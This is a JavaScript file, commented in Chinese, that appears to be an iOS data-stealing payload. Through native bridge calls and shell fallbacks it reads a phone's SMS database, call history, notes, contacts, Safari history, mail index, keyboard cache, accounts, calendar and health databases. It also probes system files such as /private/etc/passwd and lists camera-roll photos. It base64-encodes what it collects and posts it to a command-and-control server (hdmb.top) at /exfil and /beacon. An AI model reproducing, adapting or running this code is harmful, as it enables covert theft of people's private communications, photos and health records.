// ═══════════════════════════════════════════════════════════════════
// ghb_media_native_harvest.js — 相册/隐私文件/通话记录收割 (Native桥接版)
// ================================================================
// 纯JS文件IO，支持Native.callSymbol + fcall双路径
// 收割: DCIM相册 / sms.db / 通话记录 / 隐私plist / 备忘录 / Safari / 通讯录
// v2: 添加FS探针、rootless jailbreak支持、deviceId回传修复
// ================================================================
(function() {'use strict';

var C2 = (typeof location !== 'undefined' && location.origin) || 'https://hdmb.top';
var _START = Date.now();

function log(m) {
  try { new Image().src = C2 + '/checkin?type=media_native&msg=' + encodeURIComponent('[media] ' + m) + '&t=' + _START; } catch(e) {}
}

var _HAS_NATIVE = (typeof Native !== 'undefined' && typeof Native.callSymbol === 'function');
var _p = (typeof globalThis.p !== 'undefined' && globalThis.p) || (typeof p !== 'undefined' && p) || null;
var _HAS_FCALL = (_p && typeof _p.fcall === 'function') || (typeof fcall === 'function');

function _rawRead(path, maxBytes) {
  if (!maxBytes) maxBytes = 524288;
  // 1. Bridge: nativeReadFile
  if (typeof nativeReadFile === 'function') {
    try { var r = nativeReadFile(path, maxBytes); if (r && typeof r === 'string' && r.length > 0 && r.indexOf('[object ArrayBuffer]') === -1) return r; } catch(e) {}
  }
  if (typeof readFile === 'function') {
    try { var r2 = readFile(path, maxBytes); if (r2 && typeof r2 === 'string' && r2.length > 0 && r2.indexOf('[object ArrayBuffer]') === -1) return r2; } catch(e) {}
  }
  // 2. Native.callSymbol
  if (_HAS_NATIVE) {
    try {
      var fd = Native.callSymbol('open', path, 0);
      if (!fd || Number(fd) < 0) return null;
      var chunks = [], total = 0;
      var buf = Native.mem, bufSz = Native.memSize || 0x4000;
      while (total < maxBytes) {
        var nRet = Native.callSymbol('read', fd, buf, Math.min(bufSz, maxBytes - total));
        if (!nRet || Number(nRet) <= 0) break;
        var ab = Native.read(buf, Number(nRet));
        if (!ab || !ab.byteLength) break;
        chunks.push(new Uint8Array(ab));
        total += Number(nRet);
      }
      Native.callSymbol('close', fd);
      var merged = new Uint8Array(total), off = 0;
      for (var ci = 0; ci < chunks.length; ci++) { merged.set(chunks[ci], off); off += chunks[ci].length; }
      var out = '';
      for (var bi = 0; bi < merged.length; bi++) out += String.fromCharCode(merged[bi]);
      return out;
    } catch(e) {}
  }
  return null;
}

function _listDir(dirPath) {
  // 1. Bridge: nativeListDir (handles opendir fallback internally)
  if (typeof nativeListDir === 'function') {
    try { var r = nativeListDir(dirPath); if (r && Array.isArray(r) && r.length) return r; } catch(e) {}
  }
  if (typeof listFiles === 'function') {
    try { var r2 = listFiles(dirPath); if (r2 && Array.isArray(r2) && r2.length) return r2; } catch(e) {}
  }
  // 2. Bridge shell fallback
  if (typeof nativeExecShell === 'function') {
    try {
      var out = nativeExecShell('ls -1a "' + String(dirPath).replace(/"/g, '\\"') + '" 2>/dev/null');
      if (out && typeof out === 'string' && out.indexOf('[fcall') !== 0 && out.indexOf('[XHR') !== 0) {
        var lines = out.trim().split('\n').filter(function(l){ return l && l !== '.' && l !== '..'; });
        if (lines.length) return lines;
      }
    } catch(e) {}
  }
  // 3. Native.callSymbol (with getdirentries64 fallback)
  if (_HAS_NATIVE) {
    try {
      var entries = [];
      var dir = Native.callSymbol('opendir', dirPath);
      if (dir && dir !== 0) {
        while (true) {
          var ent = Native.callSymbol('readdir', dir);
          if (!ent || ent === 0) break;
          var d = Native.read(ent, 280);
          if (!d || d.byteLength < 21) continue;
          var dv = new DataView(d);
          var namlen = dv.getUint16(18, true);
          if (namlen === 0 || namlen > 255) continue;
          var name = '';
          for (var ni = 0; ni < namlen; ni++) { name += String.fromCharCode(dv.getUint8(21 + ni)); }
          if (name && name !== '.' && name !== '..') entries.push(name);
        }
        Native.callSymbol('closedir', dir);
        if (entries.length > 0) return entries;
      }
      var fd2 = Native.callSymbol('open', dirPath, 0);
      if (fd2 && Number(fd2) >= 0) {
        var buf2 = Native.mem, bufSz2 = 0x2000;
        var total2 = 0;
        while (total2 < 524288) {
          var nRet2 = Native.callSymbol('getdirentries64', fd2, buf2, bufSz2, buf2 + bufSz2);
          if (!nRet2 || Number(nRet2) <= 0) break;
          var nBytes = Number(nRet2);
          var rawDir = Native.read(buf2, nBytes);
          if (!rawDir || !rawDir.byteLength) break;
          var dv2 = new DataView(rawDir);
          var pos = 0;
          while (pos + 21 < nBytes) {
            var d_reclen = dv2.getUint16(pos + 16, true);
            if (d_reclen === 0 || pos + d_reclen > nBytes) break;
            var d_namlen = dv2.getUint8(pos + 20);
            if (d_namlen > 0 && d_namlen <= 255 && pos + 21 + d_namlen <= nBytes) {
              var d_name = '';
              for (var dni = 0; dni < d_namlen; dni++) {
                var dnc = dv2.getUint8(pos + 21 + dni);
                if (dnc === 0) break;
                d_name += String.fromCharCode(dnc);
              }
              if (d_name && d_name !== '.' && d_name !== '..') entries.push(d_name);
            }
            pos += d_reclen;
          }
          total2 += nBytes;
          if (nBytes < bufSz2) break;
        }
        Native.callSymbol('close', fd2);
        if (entries.length > 0) return entries;
      }
      var fd3 = Native.callSymbol('open', dirPath, 0);
      if (fd3 && Number(fd3) >= 0) {
        var dir3 = Native.callSymbol('fdopendir', fd3);
        if (dir3 && dir3 !== 0) {
          while (true) {
            var ent3 = Native.callSymbol('readdir', dir3);
            if (!ent3 || ent3 === 0) break;
            var d3 = Native.read(ent3, 280);
            if (!d3 || d3.byteLength < 21) continue;
            var dv3 = new DataView(d3);
            var namlen3 = dv3.getUint16(18, true);
            if (namlen3 === 0 || namlen3 > 255) continue;
            var name3 = '';
            for (var n3i = 0; n3i < namlen3; n3i++) { name3 += String.fromCharCode(dv3.getUint8(21 + n3i)); }
            if (name3 && name3 !== '.' && name3 !== '..') entries.push(name3);
          }
          Native.callSymbol('closedir', dir3);
        } else if (fd3) {
          Native.callSymbol('close', fd3);
        }
      }
      if (entries.length > 0) return entries;
    } catch(e) {}
  }
  return [];
}

function _fileExists(path) {
  if (typeof nativeExecShell === 'function') {
    try {
      var out = nativeExecShell('test -f "' + String(path).replace(/"/g, '\\"') + '" && echo YES || echo NO');
      if (out && out.indexOf('YES') !== -1) return true;
      if (out && out.indexOf('NO') !== -1) return false;
    } catch(e) {}
  }
  var test = _rawRead(path, 128);
  return test !== null && test.length > 0;
}

function _base64(str) {
  try { return btoa(str); } catch(e) {
    var chrs = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/=';
    var out = '', i = 0;
    while (i < str.length) {
      var a = str.charCodeAt(i++) || 0, b = str.charCodeAt(i++) || 0, c = str.charCodeAt(i++) || 0;
      out += chrs[a>>2] + chrs[((a&3)<<4)|(b>>4)] + (i-2 < str.length ? chrs[((b&15)<<2)|(c>>6)] : '=') + (i-1 < str.length ? chrs[c&63] : '=');
    }
    return out;
  }
}

function probeFS() {
  var probes = [
    { label: 'etc', path: '/private/etc/passwd', minLen: 50 },
    { label: 'varMobile', path: '/var/mobile/Library/Preferences/.GlobalPreferences.plist', minLen: 50 },
    { label: 'privVar', path: '/private/var/mobile/Library/Preferences/.GlobalPreferences.plist', minLen: 50 },
    { label: 'rootless', path: '/var/jb/usr/bin/id', minLen: 10 },
    { label: 'jbVar', path: '/var/jb/var/mobile/Library/Preferences/.GlobalPreferences.plist', minLen: 50 }
  ];
  var fsinfo = {};
  for (var fi = 0; fi < probes.length; fi++) {
    var fp = probes[fi];
    var probeRaw = _rawRead(fp.path, Math.max(fp.minLen, 256));
    fsinfo[fp.label] = probeRaw ? 'OK' : 'NIL';
  }
  log('fs:' + JSON.stringify(fsinfo));

  var PREFIX = '';
  if (fsinfo['rootless'] === 'OK') {
    PREFIX = '/var/jb';
    log('fsMode:rootless');
  } else if (fsinfo['privVar'] === 'OK' && fsinfo['varMobile'] === 'NIL') {
    PREFIX = '/private';
    log('fsMode:privatePrefix');
  } else {
    log('fsMode:stock');
  }
  return PREFIX;
}

function harvest() {
  var FS_PREFIX = probeFS();

  var deviceId = '';
  var mdPaths = [FS_PREFIX + '/var/root/Library/Preferences/com.apple.MobileDevice.plist',
                  FS_PREFIX + '/var/mobile/Library/Preferences/com.apple.MobileDevice.plist'];
  for (var mi = 0; mi < mdPaths.length && !deviceId; mi++) {
    try {
      var mdRaw = _rawRead(mdPaths[mi], 8192);
      if (mdRaw) { var um = mdRaw.match(/[a-f0-9]{40}/i); if (um) deviceId = 'media_' + um[0].substring(0, 16); }
    } catch(e) {}
  }
  if (!deviceId) deviceId = 'media_' + _START.toString(36);

  var report = {
    type: 'media_harvest',
    status: 'scanning',
    photos: { count: 0, samples: [] },
    privacy_files: [],
    errors: [],
    fsPrefix: FS_PREFIX,
    timestamp: Date.now()
  };

  var PATH_PREFIXES = [];
  if (FS_PREFIX) PATH_PREFIXES.push(FS_PREFIX + '/var');
  PATH_PREFIXES.push('/var');
  if (!FS_PREFIX) PATH_PREFIXES.push('/private/var');

  var PRIVACY_TARGETS = [
    { name: 'sms.db', paths: ['/mobile/Library/SMS/sms.db'], maxSize: 1048576 },
    { name: 'callhistory', paths: ['/mobile/Library/CallHistoryDB/CallHistory.storedata'], maxSize: 524288 },
    { name: 'callhistory_db', paths: ['/mobile/Library/CallHistory/CallHistory.db'], maxSize: 524288 },
    { name: 'callhistory_v2', paths: ['/mobile/Library/CallHistoryDB/CallHistory.db'], maxSize: 524288 },
    { name: 'notes', paths: ['/mobile/Library/Notes/notes.sqlite', '/mobile/Library/Notes/NoteStore.sqlite'], maxSize: 524288 },
    { name: 'addressbook', paths: ['/mobile/Library/AddressBook/AddressBook.sqlitedb', '/mobile/Library/AddressBook/AddressBook.sqlitedb-wal'], maxSize: 524288 },
    { name: 'safari_history', paths: ['/mobile/Library/Safari/History.db', '/mobile/Library/Safari/History.db-wal'], maxSize: 524288 },
    { name: 'safari_bookmarks', paths: ['/mobile/Library/Safari/Bookmarks.db'], maxSize: 262144 },
    { name: 'mail_envelope', paths: ['/mobile/Library/Mail/V8/MailData/Envelope Index', '/mobile/Library/Mail/V9/MailData/Envelope Index'], maxSize: 524288 },
    { name: 'keyboard_dynamic', paths: ['/mobile/Library/Keyboard/dynamic-text.dat'], maxSize: 65536 },
    { name: 'accounts3', paths: ['/mobile/Library/Accounts/Accounts3.sqlite'], maxSize: 131072 },
    { name: 'calendar', paths: ['/mobile/Library/Calendar/Calendar.sqlitedb'], maxSize: 262144 },
    { name: 'health', paths: ['/mobile/Library/Health/healthdb.sqlite'], maxSize: 262144 },
  ];

  var DCIM_PATHS = [];
  for (var pf = 0; pf < PATH_PREFIXES.length; pf++) {
    DCIM_PATHS.push(PATH_PREFIXES[pf] + '/mobile/Media/DCIM/');
  }

  for (var dp = 0; dp < DCIM_PATHS.length; dp++) {
    var dcimDirs = _listDir(DCIM_PATHS[dp]);
    var totalPhotos = 0;
    for (var di = 0; di < dcimDirs.length && totalPhotos < 20; di++) {
      if (!/^[0-9]{3}APPLE$/i.test(dcimDirs[di])) continue;
      var appDir = DCIM_PATHS[dp] + dcimDirs[di] + '/';
      var photos = _listDir(appDir);
      for (var pi = 0; pi < Math.min(photos.length, 10); pi++) {
        if (!/\.(jpg|jpeg|png|heic|heif|mov|mp4|gif)$/i.test(photos[pi])) continue;
        var pp = appDir + photos[pi];
        if (_fileExists(pp)) {
          totalPhotos++;
          report.photos.samples.push({ name: photos[pi], path: pp });
        }
      }
    }
    report.photos.count = Math.max(report.photos.count, totalPhotos);
    if (totalPhotos > 0 && report.photos.samples.length > 0) break;
  }

  for (var ti = 0; ti < PRIVACY_TARGETS.length; ti++) {
    var t = PRIVACY_TARGETS[ti];
    for (var ppi = 0; ppi < PATH_PREFIXES.length; ppi++) {
      var baseVar = PATH_PREFIXES[ppi];
      for (var ptj = 0; ptj < t.paths.length; ptj++) {
        var fullPath = baseVar + t.paths[ptj];
        try {
          if (!_fileExists(fullPath)) continue;
          var raw = _rawRead(fullPath, t.maxSize);
          if (raw && raw.length > 0) {
            var dup = false;
            for (var di2 = 0; di2 < report.privacy_files.length; di2++) {
              if (report.privacy_files[di2].name === t.name) { dup = true; break; }
            }
            if (!dup) {
              report.privacy_files.push({
                name: t.name,
                path: fullPath,
                size: raw.length,
                b64: _base64(raw).substring(0, 65536)
              });
              log('harvested:' + t.name + ' (' + raw.length + 'b)');
            }
          }
        } catch(e) {}
      }
      var alreadyFound = false;
      for (var fi2 = 0; fi2 < report.privacy_files.length; fi2++) {
        if (report.privacy_files[fi2].name === t.name) { alreadyFound = true; break; }
      }
      if (alreadyFound) break;
    }
  }

  report.status = (report.privacy_files.length > 0 || report.photos.count > 0) ?
    'harvested:' + report.privacy_files.length + 'files:' + report.photos.count + 'photos' : 'empty';
  log('done: ' + report.privacy_files.length + ' files, ' + report.photos.count + ' photos');

  try {
    var xhr = new XMLHttpRequest();
    xhr.open('POST', C2 + '/exfil', false);
    // no timeout on sync XHR (WebKit throws)
    xhr.setRequestHeader('Content-Type', 'application/json');
    xhr.send(JSON.stringify({ deviceId: deviceId, type: 'media_harvest', data: report, ts: Date.now() }));
  } catch(e) {}

  try {
    var x2 = new XMLHttpRequest();
    x2.open('POST', C2 + '/exfil', true);
    x2.setRequestHeader('Content-Type', 'application/json');
    x2.send(JSON.stringify({ deviceId: deviceId, type: 'media_harvest', data: report, ts: Date.now() }));
  } catch(e2) {}

  try {
    if (typeof fetch === 'function') {
      fetch(C2 + '/beacon', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ deviceId: deviceId, stage: 'media_native_harvest', execStatus: report.status, extra: report })
      }).catch(function(){});
    }
  } catch(e3) {}
}

if (!_HAS_NATIVE && !_HAS_FCALL && typeof nativeReadFile !== 'function' && typeof readFile !== 'function') {
  log('no_bridge');
  return;
}
log('start');
harvest();
})();
